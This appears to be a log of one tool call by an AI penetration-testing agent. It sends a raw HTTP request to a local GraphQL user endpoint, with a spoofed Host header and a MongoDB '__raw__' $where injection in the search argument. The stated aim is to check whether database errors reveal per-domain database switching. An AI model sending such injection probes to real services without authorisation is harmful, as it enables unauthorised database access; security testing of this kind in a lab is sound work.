# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用绝对 URI + Host: heytheregotrythis.com 的原始报文配合 $where 抛错，观察错误前缀中的数据库名是否随 Host 域变化（验证是否存在按域切库）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"POST http://127.0.0.1:5003/api/users HTTP/1.1\r\nHost: heytheregotrythis.com\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/json\r\nContent-Length: 123\r\n\r\n{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","save-packet":true,"timeout":10},"identifier":"host_db_switch_check"}
```

